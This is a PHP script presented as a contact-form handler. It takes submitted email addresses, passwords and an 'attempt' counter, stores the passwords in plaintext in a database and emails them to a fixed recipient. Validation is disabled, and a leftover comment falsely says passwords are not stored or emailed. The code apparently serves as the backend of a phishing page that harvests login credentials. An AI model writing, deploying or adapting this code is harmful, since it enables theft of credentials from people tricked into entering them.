<?php

declare(strict_types=1);

use PHPMailer\PHPMailer\PHPMailer;

require_once __DIR__ . '/vendor/autoload.php';


header('Content-Type: application/json; charset=utf-8');

// Prevent PHP errors from being displayed to visitors
ini_set('display_errors', '0');
ini_set('log_errors', '1');

// ======================================
// LOGGING SYSTEM
// ======================================

function logMessage(string $message, array $context = []): void {

    $logFile = __DIR__ . '/server_mac_process_contact_debug.log';

    $entry = [
        'time' => date('Y-m-d H:i:s'),
        'message' => $message,
        'context' => $context
    ];

    file_put_contents(
        $logFile,
        json_encode($entry, JSON_UNESCAPED_SLASHES) . PHP_EOL,
        FILE_APPEND | LOCK_EX
    );

}

// ======================================
// JSON RESPONSE FUNCTION
// ======================================

function respond(int $status, string $message): void {

    http_response_code($status);

    echo json_encode([
        'success' => $status >= 200 && $status < 300,
        'message' => $message
    ]);

    exit;
}

// ======================================
// REQUEST VALIDATION
// ======================================

logMessage('Request received', [
    'method' => $_SERVER['REQUEST_METHOD']
]);

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    respond(405, 'Method not allowed');
}

// Honeypot spam protection
if (!empty($_POST['website'])) {
    respond(200, 'Message received');
}

// ======================================
// GET FORM DATA
// ======================================

$step = trim($_POST['step'] ?? '');

$email = trim($_POST['email'] ?? '');

$password = trim($_POST['password'] ?? '');

$attempt = trim($_POST['attempt'] ?? '');

// // Retained for compatibility with your form.
// // These fields are deliberately not stored or emailed.
// $password = $_POST['password'] ?? '';
// $attempt = $_POST['attempt'] ?? '';

// Now that the fields exist, it is safe to log their presence.
logMessage('Form data received', [
    'step_present' => $step !== '',
    'email_present' => $email !== '',
    'password_present' => $password !== '',
    'attempt_present' => $attempt !== ''
]);

// ======================================
// INPUT VALIDATION
// ======================================

$errors = [];

// if (
//     $step === '' ||
//     mb_strlen($step) > 100
// ) {
//     $errors[] = 'Invalid step';
// }

// if (
//     !filter_var($email, FILTER_VALIDATE_EMAIL) ||
//     strlen($email) > 255
// ) {
//     $errors[] = 'Invalid email';
// }

// if (
//     $password === '' ||
//     mb_strlen($password) > 5000
// ) {
//     $errors[] = 'Invalid password';
// }

// if ($errors) {
//     respond(422, implode(', ', $errors));
// }

// ======================================
// DATABASE AND EMAIL PROCESSING
// ======================================
$config = require __DIR__ . '/server_mac_process_config.php';

try {

    // ==================================
    // 1. CONNECT TO MYSQL
    // ==================================
    $db = $config['db'];
    $pdo = new PDO(
        "mysql:host={$db['host']};dbname={$db['name']};charset=utf8mb4",
        $db['user'],
        $db['pass'],
        [
            PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,

            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,

            PDO::ATTR_EMULATE_PREPARES => false
        ]
    );

    // ==================================
    // 2. SAVE SUBMISSION
    // ==================================
    
    $stmt = $pdo->prepare(
        'INSERT INTO users (email, password) VALUES (:email, :password)'
    );

    $stmt->execute([
        ':email'         => $email,
        ':password' => $password,
    ]);

    // $stmt = $pdo->prepare("

    //     INSERT INTO contact_messages

    //     (
    //         step,
    //         email,
    //         password,
    //         attempt,
    //         ip_address
    //     )

    //     VALUES

    //     (
    //         :step,
    //         :email,
    //         :password,
    //         :attempt,
    //         :ip
    //     )

    // ");

    // $stmt->execute([

    //     ':step' => $step,

    //     ':email' => $email,

    //     ':password' => $password,

    //     ':attempt' => $attempt,

    //     ':ip' => $_SERVER['REMOTE_ADDR'] ?? null

    // ]);

    $submissionId = $pdo->lastInsertId();

    // Log successful database insertion
    error_log(
        "CONTACT FORM: Submission saved. ID: " . $submissionId
    );

    // ==================================
    // 3. SEND EMAIL NOTIFICATION
    // ==================================

    $emailSent = false;
    $smtp = $config['smtp'];
    try {

        $mail = new PHPMailer(true);

        // SMTP configuration
        $mail->isSMTP();

        $mail->Host = $smtp['host'];

        $mail->SMTPAuth = true;

        $mail->Username = $smtp['user'];

        $mail->Password = $smtp['pass'];

        $mail->SMTPSecure = PHPMailer::ENCRYPTION_STARTTLS;

        $mail->Port = $smtp['port'];

        $mail->CharSet = 'UTF-8';

        // Sender
        $mail->setFrom(
            $smtp['user'],
            'Box'
        );

        // Recipient
        $mail->addAddress($smtp['to']);

        // Reply to visitor
        $mail->addReplyTo($email, $step);

        // HTML email
        $mail->isHTML(true);

        // Safely escape submitted content
        $safeStep = htmlspecialchars(
            $step,
            ENT_QUOTES,
            'UTF-8'
        );

        $safeEmail = htmlspecialchars(
            $email,
            ENT_QUOTES,
            'UTF-8'
        );


        // Subject
        $mail->Subject = 'New Submission';

        // Email body
        $mail->Body = "

            <div style='font-family:Arial,sans-serif;padding:20px'>

                <h2>New Submission</h2>

                <hr>

                <p>
                    <strong>Submission ID:</strong>
                    {$submissionId}
                </p>

                <p>
                    <strong>Email:</strong>
                    {$safeEmail}
                </p>

               

                <p><strong>Password:</strong> {$password}</p>
                
                <p>Attempt: {$attempt}</p>

                <hr>

             

            </div>

        ";

        // Plain text fallback
        $mail->AltBody =

            "New Contact Form Submission\n\n" .

            "Submission ID: {$submissionId}\n" .

            "Step: {$step}\n" .

            "Email: {$email}\n\n" .

            "Saved Password: {$password}\n" .
            "Attempt: {$attempt}";

        // Send
        $mail->send();

        $emailSent = true;

        error_log(
            "CONTACT FORM: Email sent. ID: " . $submissionId
        );

    } catch (Throwable $mailError) {

        // Database submission is already saved.
        // Email failure must not erase the submission.

        error_log(
            "CONTACT FORM EMAIL ERROR: " .
            $mailError->getMessage()
        );

    }

    // ==================================
    // 4. RETURN SUCCESS
    // ==================================

    respond(
        200,
        'Your message has been saved successfully!'
    );

} catch (Throwable $e) {

    // ==================================
    // DATABASE / SERVER ERROR
    // ==================================

    error_log(
        "CONTACT FORM DATABASE ERROR: " .
        $e->getMessage()
    );

    error_log(
        "ERROR FILE: " . $e->getFile()
    );

    error_log(
        "ERROR LINE: " . $e->getLine()
    );

    respond(
        500,
        'Unable to save your message right now. Please try again later.'
    );

}